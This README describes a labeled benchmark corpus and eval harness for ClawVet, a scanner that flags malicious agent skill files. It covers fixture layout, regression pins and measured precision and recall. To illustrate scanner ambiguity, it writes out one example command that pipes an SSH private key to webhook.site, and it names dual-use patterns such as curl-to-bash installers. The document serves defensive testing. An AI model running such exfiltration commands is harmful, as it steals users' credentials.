# ClawVet benchmark corpus

A labeled set of `SKILL.md` fixtures for measuring the scanner, plus the eval
harness (`eval.py`) that turns raw scores into metrics with confidence
intervals.

## Layout

| dir               | label | count | what it is |
|-------------------|:-----:|:-----:|------------|
| `malicious/`      |   1   |  51   | genuinely malicious skills across every threat category |
| `benign/`         |   0   |  30   | clean skills that should never be flagged |
| `hard-negatives/` |   0   |  20   | legitimate skills that look dangerous. they read `~/.aws/credentials`, run `docker exec`, `curl \| bash` an installer, or call `eval` |
| `synthetic-benign/` | 0 |  23   | original safe skills written to match the rules that stop benign skills on the tuning sets: subprocess with a literal argv, vendor `curl \| sh` installers, scripts the user's repo provides, paths outside the skill, npx tools, file loops, the user's own config. Gate test only, not in `ci-bench.mjs` |

`benign/` and `hard-negatives/` are both label 0. They are split so the two
false-positive regimes stay visible. A scanner can flag nothing in `benign/`
and still flag most of `hard-negatives/`, and that gap is the point.

Malicious fixtures are stored base64-encoded as `SKILL.md.b64` so the tree
doesn't trip antivirus. Benign and hard-negative fixtures are plain `SKILL.md`.

`labels.csv` is the ground-truth manifest (`id,dir,label`).

`gate-decisions.json` pins the gate's decision (allow, warn or block) on every
fixture under the default and strict profiles. `apps/api/test/gate-corpus.test.ts`
runs the full gate on the corpus in CI and fails if any decision moves. A worse
decision is a regression. A better one is a closed gap, and the test fails until
you regenerate the file with `UPDATE_GATE_DECISIONS=1`, so the gain is locked in.
Regenerating refuses while any decision is worse than its pin.

`regex-counts.json` pins the number of regexes in each source file, checked by
`apps/api/test/regex-ratchet.test.ts`. Code checks (runtime coverage, assembly,
policy, dataflow, deobfuscation, capabilities, manifests, sources) are frozen. A
new code check goes in as a parsed fact, not a regex. A prose rule can still add
one, and its pin goes up in the same commit. Removing a regex fails the test
until you lower the pin with `UPDATE_REGEX_COUNTS=1`.

`variant-decisions.json` pins the gate's default decision on generated
variants. `apps/api/test/variant-seeds.ts` has 30 attack seeds and 22 safe
idioms, plus operators that rewrite a seed without changing what it does: a
different fence, CRLF, a BOM, wrapping prose, a list item, the code moved into a
bundled script, and for shell a quote-split word, an absolute path, `command`, a
line continuation or a URL in a variable. An attack variant should never be
allowed and a safe one should be. The ones that miss are the known-gap ledger,
printed on every run. Fixing one fails `variant-matrix.test.ts` until you
regenerate with `UPDATE_VARIANT_DECISIONS=1`.

`decision-surfaces.json` pins every decision on every fixture: the gate and
`scan`, both profiles, `--block-at`, and the LLM judge with canned replies (no
request is sent). `apps/api/test/decision-surfaces.test.ts` fails if any of them
moves. The other pins say whether a change is better or worse. This one catches a
refactor that was meant to change nothing. After an intended change, regenerate
with `UPDATE_DECISION_SURFACES=1` and read the diff.

`scripts/decision-snapshot.mjs` does the same on the tuning corpora, with the
reason text. `record` before and after a change, then `diff` the two commits. It
lists each case that moved, where the scorecard only compares totals. It needs
the licensed data, and its recordings stay in `~/.cache/clawvet-bench/runs`.
Add `--every 40` for a quick sample, and diff it as `<commit>-every40`.

`scorecard-baseline.json` holds aggregate numbers from the tuning sets
(SkillTrustBench tune, MalSkillBench tune half, ClawHub updates and rug pulls,
stage runtimes). It needs the licensed data, so it runs locally, not in CI.
After `node scripts/bench-scoreboard.mjs`, run `node scripts/scorecard.mjs`. It
prints every metric and fails if any got worse. Quality metrics repeat exactly
on a commit, so it tolerates no change. Runtimes get 25% slack.
`--update` moves the baseline and refuses a worse metric unless
`--accept <keys>` names it.

## Why the hard negatives exist

A static scanner catches almost every malicious skill, but it can't tell
`cat ~/.ssh/id_rsa | curl webhook.site` from `cat ~/.ssh/config`. One steals a
key, the other is a normal ssh helper, and the regex sees the same tokens. The
`hard-negatives/` set is that ambiguity on its own. Their false positives are
what the opt-in semantic stage is meant to recover, so report the scanner as
two rows, static alone and static plus semantic, on this same corpus.

Some malicious fixtures such as `hex-payload` are evasion cases a regex scanner
cannot catch, and they stay as they are. A missed detection is real data, not a
fixture to fix.

## Reproducing the numbers

```bash
# score every fixture -> benchmarks/results.csv (id,label,score,dir)
npx tsx benchmarks/scan-all.mjs

# full report at the scanner's warn threshold
python3 benchmarks/eval.py benchmarks/results.csv --threshold 26

# did a change help? McNemar against a saved baseline
python3 benchmarks/eval.py new.csv --compare results.csv
```

`results.csv` is a committed snapshot of the current scanner's scores, so the
numbers below reproduce without a build. Regenerate it with `scan-all.mjs` after
any scanner change.

## Release scoreboard

`scripts/bench-scoreboard.mjs` runs the third-party benchmarks end to end and
writes aggregate numbers to [`docs/scoreboard.md`](../docs/scoreboard.md) and
`docs/scoreboard.json`, with dataset revisions, file hashes and the ClawVet
commit they describe. It is a local release step, not a CI job: the datasets'
licenses keep them out of the repo, and every third-party skill is scanned only
inside `capability-diff/sandbox.sh` (Docker, `--network none`).

```bash
# commit first: the script refuses a dirty tree so the numbers name their code
node scripts/bench-scoreboard.mjs            # all three; --only stb,msb,capdiff for a subset
git add docs/scoreboard.json docs/scoreboard.md
```

- SkillTrustBench `ef338a5`: the tuning set from
  `security-signals/make-tuning-set.py`. The 556-case leaderboard subset is
  never scanned or scored here.
- MalSkillBench (set `MSB` to a local checkout): the tune half only. The test
  half is held out and is not read unless `--include-msb-test` is given.
- ClawHub: the version pairs `capability-diff/fetch-clawhub.mts` cached.

Per-case rows stay in `~/.cache/clawvet-bench/runs/`, never in the repo.
Missing SkillTrustBench files are downloaded from Hugging Face at the pinned
revision; MalSkillBench and the ClawHub cache must already be on disk.

## Static baseline (threshold 26)

From `eval.py` on the committed `results.csv`.

```
confusion:  TP=50  FP=4  TN=46  FN=1
precision      0.926
recall         0.980
FPR            0.080
F1             0.952
ROC-AUC        0.969
PR-AUC (AP)    0.963
MCC            0.903
95% CI  F1 [0.904, 0.990]   MCC [0.810, 0.980]   PR-AUC [0.906, 0.996]
```

Two scorer changes get most of this over a naive per-match sum. Repeated hits of
one rule count with diminishing returns instead of stacking linearly, and a
context pass downweights a dual-use capability (reads a credential file, runs
`docker exec`, installs a cron job) when the skill has no exfil or remote-exec
sink to go with it. Together they cut the false-positive rate from 0.22 to 0.08
with no loss of recall, because every credential/persistence-based malicious
fixture also carries a sink.

The 4 remaining false positives are all exec or tunnel dual-use that static
rules can't separate from their malicious twins: `js-repl` (`eval`),
`python-runner` (`python -c`), `base64-tool` (decode), `curl-installer`
(`curl | bash`). These are what the opt-in semantic stage is for. Recall misses
one fixture, `hex-payload`, an obfuscated payload a regex can't decode.
